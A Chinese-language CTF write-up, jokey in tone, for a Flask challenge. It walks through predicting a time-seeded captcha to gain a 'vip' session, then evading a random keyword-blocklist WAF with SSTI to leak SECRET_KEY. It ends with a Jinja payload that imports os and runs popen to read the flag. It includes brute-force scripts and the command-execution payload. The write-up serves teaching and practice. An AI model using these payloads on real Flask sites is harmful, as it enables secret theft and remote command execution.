很明显，最终利用点就是 story 路由下的 render_template_string, 众所周知，这是 SSTI 的触发点.

但是参数是从 session 里面取出来的，你能伪造吗，那怎么说也得拿到 SECRET_KEY 啊，怎么拿到呢，通过 stroy 路由 ssti拿到，那我怎么 ssti, 先伪造 session, 那我怎么伪造 session, 先拿到 SECRET_KEY, 那我怎么拿到 SCECRET_KEY 呢，先 ssti…

坑爹呢！这是，😓(bushi)

好吧，正解其实是:

通过 write 路由写 session 的 story, 但是 write 路由利用有个条件，要伪造 vip, 那怎么伪造 vip, 那必然是先拿到 SECRET_KEY… 我说婷婷，打住，没完了是吧🤪.

vip 路由下能够让我们 session 中的 vip 为 true

```python
def vip():
    captcha = generate_code()
    captcha_user = request.json.get('captcha', '')
    if captcha == captcha_user:
        session['vip'] = True
    return render_template("home.html")
@app.route('/story', methods=['GET'])
```

不过条件是 generate_code 等于传入的 captcha, 而 generate_code 的生成逻辑是随机的四位，而且每访问一次都会变，直接爆破的人建议魔法披风.

我看看这个 captcha 的生成是怎么个事

```python
def generate_code(length: int = 4):
    characters = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz'
    return ''.join(random.choice(characters) for _ in range(length))
```

这玩个 p 啊，随机生成，我看看这个 class 怎么个事

```python
class Captcha:
    lookup_table: t.List[int] = [int(i * 1.97) for i in range(256)]

    def __init__(self, width: int = 160, height: int = 60, key: int = None, length: int = 4,
                 fonts: t.Optional[t.List[str]] = None, font_sizes: t.Optional[t.Tuple[int]] = None):
        self._width = width
        self._height = height
        self._length = length
        self._key = (key or int(time.time())) + random.randint(1,100)
        self._fonts = fonts or DEFAULT_FONTS
        self._font_sizes = font_sizes or (42, 50, 56)
        self._truefonts: t.List[FreeTypeFont] = []
        random.seed(self._key)
```

哦，原来是有种子的呀，那没事了 (nmsl).

这种子是当前时间戳的取证拼接 1 到 100 的随机数.

显然 time 我们可以自己本地生成，1 到 100 的随机数，凹概率你不会？爆破他个几百上千次，总能终出的.

终出不了也别干了，机器爆破这么多次，1 到 100 总得终出吧.🥵

```python
def captcha():
    gen = Captcha(200, 80)
    buf , captcha_text = gen.generate()

    session['captcha'] = captcha_text
    return buf.getvalue(), 200, {
        'Content-Type': 'image/png',
        'Content-Length': str(len(buf.getvalue()))
    }
    @app.route('/vip', methods=['POST'])
```

为此我们需要访问 captcha, 每次以当前时间戳 + 随机数为种子重置这个对象，所以要先访问 captch, 再访问 /vip.

流程是

```python
重置Captcha对象,以当前时间戳加1至100随机数->gen.generate()生成第一次随机数->/vip路由调用generate_code随机生成
```

因此，我们也需要对轴

```python
gen = Captcha(200, 80, int(time.time()) + random.randint(1, 100))
  gen.generate()
  requests.get(url1 + "captcha", headers=headers)

```

首先完成这些操作，然后访问 captcha 路由，此时轴对上了

```python
captcha = generate_code()
```

接下来生成一次 generate_code (), 并且访问 vip, 此时步调一致了，倘若种子一样，这样的请求不到 1 秒能完成，不会改变时间戳，那么本地生成的 code 和题目一样，就能够拿到 vip 了

今は👴の勝利だ

これが👴の最後のエクスポート！

```python
import random

import requests
from utils.captcha import Captcha,generate_code
import time
url1 ="http://127.0.0.1:15000/"
url2 = "http://127.0.0.1:5001/"
while 1:
    headers={"User-Agent":"Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Win64; x64; Trident/5.0)",

                          "Connection":"close" ,
"Accept-Encoding":"gzip, deflate",
"Accept-Language":"en",
"Accept":"*/*"
             }
    # timekey = int(time.time())

    gen = Captcha(200, 80, int(time.time()) + random.randint(1, 100))
    gen.generate()
    captcha = generate_code()
    requests.get(url1 + "captcha", headers=headers)

    # rawBody = "{\"captcha\":\""+captcha+"\"}"
    json = {"captcha": captcha}
    # print("json:" + f"{json}")

    session = requests.session()
    headers2 = {"Accept": "*/*", "User-Agent":
        "Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Win64; x64; Trident/5.0)",
                "Connection": "close", "Accept-Encoding": "gzip, deflate", "Accept-Language": "en",
                "Content-Type": "application/json"}
    cookies = {"session": "eyJjYXB0Y2hhIjoidHBUViJ9.ZUDlMw.Iwx2YVR3CqHYbpqySJWOEJX1hac"}
    res = session.post(url1 + "vip", json=json, headers=headers, cookies=cookies)
    try:
        print(res.headers['Set-Cookie'])
        break
    except:
        continue
```

因为爆破，凹概率，循环跑就行

![微信截图_20231101112607](./images/11.webp)

哈哈哈！👴は一番の天才だ

有 waf, 面白い！

```python
rule = [
    ['\\x','[',']','.','getitem','print','request','args','cookies','values','getattribute','config'],                   # rule 1
    ['(',']','getitem','_','%','print','config','args','values','|','\'','\"','dict',',','join','.','set'],              # rule 2
    ['\'','\"','dict',',','config','join','\\x',')','[',']','attr','__','list','globals','.'],                           # rule 3
    ['[',')','getitem','request','.','|','config','popen','dict','doc','\\x','_','\{\{','mro'],                          # rule 4
    ['\\x','(',')','config','args','cookies','values','[',']','\{\{','.','request','|','attr'],                          # rule 5
    ['print', 'class', 'import', 'eval', '__', 'request','args','cookies','values','|','\\x','getitem']                  # rule 6
]
def minic_waf(input):
    waf_seq = random.sample(range(21),3)
    for index in range(len(waf_seq)):
        waf_seq[index] = transfrom(waf_seq[index])
        if not singel_waf(input, rule[waf_seq[index]]):
            return False
    return True
```

规则比较独特，六个规则随机生成三个，其实只需满足一条就行，同样是凹概率.

这种 ssti 随便打，拿个密钥先.

```python
import requests

url1 ="http://127.0.0.1:15000/"

data = {
"story"
:
"{{config}}"
}
cookies = {"session":"eyJ2aXAiOnRydWV9.ZUHlMg.eUH9ICmOx6JUujFsb8MxYu4QkOE"}
session = requests.session()
while 1:
    res = requests.post(url=url1+"write",json=data,cookies=cookies)
    if "success" in res.text:
        cookie = res.headers['Set-Cookie'].split("=")[1].split(";")[0]
        print(cookie)
        res2 = requests.get(url=url1+"story",cookies = {"session":cookie})
        print(res2.text)
        break
```

这种爆破对👴来说还是太简单了，随随便便写个脚本冲了

拿到密钥能干很多事了，

```python
app.config['SECRET_KEY'] = '6e409b39-94e4-4557-9549-961bafdebf98'

@app.route('/story', methods=['GET'])
def session_get():
    session['story'] = "{{url_for.__globals__.__builtins__['__import__']('os').popen('cat flag').read()}}"
    return session['story']
```

👴不想跑 flasksession 脚本，太懒了，费劲，😡,👴就直接在路由里面设置了.

![微信截图_20231101135012](./images/12.webp)

eeeeeeeeez!

其它简单的题，👴不想动了.

终于🐛完了，好📕👚啊

これが君の知らない物語
